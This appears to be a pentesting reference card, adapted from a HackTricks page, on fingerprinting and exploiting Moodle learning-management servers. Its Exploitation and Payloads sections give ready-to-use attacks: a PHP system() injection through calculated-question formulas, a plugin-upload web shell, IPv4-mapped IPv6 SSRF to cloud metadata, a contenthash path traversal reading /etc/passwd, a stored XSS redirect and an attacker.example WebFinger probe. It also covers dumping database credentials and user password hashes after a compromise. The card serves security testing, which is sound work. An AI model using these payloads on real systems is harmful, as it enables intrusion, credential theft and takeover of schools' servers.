# Moodle

`network-services-pentesting/pentesting-web/moodle.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/moodle.md)

> Moodle fingerprinting and exploitation: version/plugin recon from world-readable files, plugin-upload RCE, calculated-questions RCE, DNS-rebinding/IPv4-mapped SSRF, backup contenthash path traversal file read, Drive-repo arbitrary write, and live-log stored XSS.

## Fire when you see (fingerprints)
- /<moodle>/README.txt, lib/upgrade.txt, question/upgrade.txt, composer.lock, composer.json, admin/environment.xml
- /mod/, /blocks/, /theme/, /auth/, /local/ plugin directory structure
- tests/behat/*.feature files (precise version fingerprint)
- MoodleSession cookie + sesskey parameter
- login/ admin panel; version.php / upgrade.txt per plugin
- Server banners e.g. Apache/2.4.x PHP/7.4.x with x-powered-by PHP


## Detection
- droopescan scan moodle -u http://host/<path>/ ; moodlescan.py -a then -k -r -u ...; badmoodle -l 3; cmsmap
- Manual recon: curl README.txt, lib/upgrade.txt, composer.lock, behat .feature files to fingerprint exact branch
- Treat scanner versions as hypotheses; cross-check Moodle security announcements + Snyk; enumerate only present plugins
- SSRF test on calendar/import.php and file-picker URL downloader (serve attacker HTML with embedded img tags)
- Patch checks (safe): contenthash must match ^[a-f0-9]{40}$ on restore; prepare_file clean_param PARAM_FILE; loglive format_text FORMAT_PLAIN


## Exploitation
- Plugin-upload RCE: with moodle/site:config capability install malicious plugin (pentestmonkey shell ZIP or HoangKien1020/Moodle_RCE), trigger /blocks/rce/lang/en/block_rce.php?cmd=id
- Calculated-questions RCE (fixed 4.4.2/4.3.6/4.2.9/4.1.12): set answer formula (1)->{system($_GET[chr(97)])} via /question/bank/editquestion/question.php, continue wizard, re-open with &a=id
- SSRF (Quarkslab 2025): TOC/TOU DNS rebinding bypasses IP blocklist (check != final curl_exec resolution) to reach localhost/internal/IMDSv1
- IPv4-mapped IPv6 SSRF bypass (fixed 5.2.2/5.1.6/5.0.9/4.5.13): http://[::ffff:127.0.0.1]/ , [::ffff:169.254.169.254]/
- Backup .mbz contenthash path traversal file read (fixed 5.2.1/5.1.5/5.0.8/4.5.12): set <contenthash>../../../../etc/passwd</contenthash> in files.xml, restore, download File resource
- Google Drive repository arbitrary file write: set Drive file metadata name to ../ traversal, select as access-controlled link; contents written outside request dir -> RCE if webroot writable (CVE-2026-7275)
- Stored XSS via rejected WebFinger redirect: attacker WebFinger returns 302 Location: http://127.0.0.1/<img src=x onerror=alert(1)>, rendered in /report/loglive (CVE-2025-26529)


## Escalation
- Teacher -> manager (course-enrolment privesc) -> enable plugin install -> RCE on older branches
- SSRF -> IMDSv1 instance metadata theft -> cloud pivot
- Arbitrary file write to PHP-executable webroot -> RCE
- Post-exploit: find moodle/config.php DB creds, dump mdl_user email/username/password


## Bypasses
- DNS rebinding defeats host/IP allowlist (allowlist check and curl_exec use different resolution)
- IPv4-mapped IPv6 literal (::ffff:127.0.0.1) evades IPv6-only blocklist comparison
- PARAM_NOTAGS on profileurl stripped -> move HTML into second-hop redirect Location path instead
- Calculated-question wildcard replacement avoided by forcing generated select value to 0; tight char limits via acos(2)/XOR strings/PHP variable functions


## Payloads
```
droopescan scan moodle -u http://host/<path>/
(1)->{system($_GET[chr(97)])}
http://host/<path>/blocks/rce/lang/en/block_rce.php?cmd=id
curl -g 'http://[::ffff:169.254.169.254]/latest/meta-data/'
<contenthash>../../../../../../../../etc/passwd</contenthash>
HTTP/1.1 302 Found\nLocation: http://127.0.0.1/<img src=x onerror=alert(1)>
POST lib/ajax/service.php?sesskey=..&info=tool_moodlenet_verify_webfinger with profileurl probe@attacker.example
```


## Tools
- droopescan
- moodlescan (inc0d3)
- badmoodle (cyberaz0r)
- CMSMap (dionach)
- HoangKien1020/Moodle_RCE
- Metasploit exploit/linux/http/moodle_rce
- curl -g (IPv6 literal SSRF)
- bsdtar/zip (craft .mbz)
- jq + Google Drive files.update API


## Notes
- Scanners mainly for fingerprinting - verify exploitability manually on modern Moodle
- Drive-repo write uses Drive metadata name, not file-picker name; needs repository/googledocs:view + access-controlled-link form (assignment submission)
- Prove writes/reads with benign marker first, never assume webroot or read sensitive file
- config.php holds DB credentials for post-exploitation

